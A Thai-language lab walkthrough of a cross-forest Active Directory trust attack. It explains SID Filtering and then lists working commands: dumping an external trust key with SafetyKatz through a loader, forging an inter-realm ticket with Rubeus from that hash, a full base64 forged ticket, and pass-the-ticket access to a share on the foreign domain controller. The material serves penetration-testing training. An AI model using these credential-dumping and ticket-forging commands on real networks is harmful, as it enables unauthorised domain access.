# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```


หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:9d8dc96c878b7168cbc1e1c505cb6bde /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

| Entry                        | ใช้เมื่อไหร่                                   |
| ---------------------------- | ---------------------------------------------- |
| **[In] dollarcorp→eurocorp** | ✅ ปลอมตั๋วไปโจมตี eurocorp (Obj.20)            |
| [Out] eurocorp→dollarcorp    | ถ้า eurocorp โจมตี dollarcorp กลับ             |
| [In-1]                       | key เก่า ไม่ใช้แล้ว                            |
| [In] dollarcorp→moneycorp    | ใช้สำหรับ Obj.18 (child→parent) คนละ objective |

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**


```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket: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
```

```powershell
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?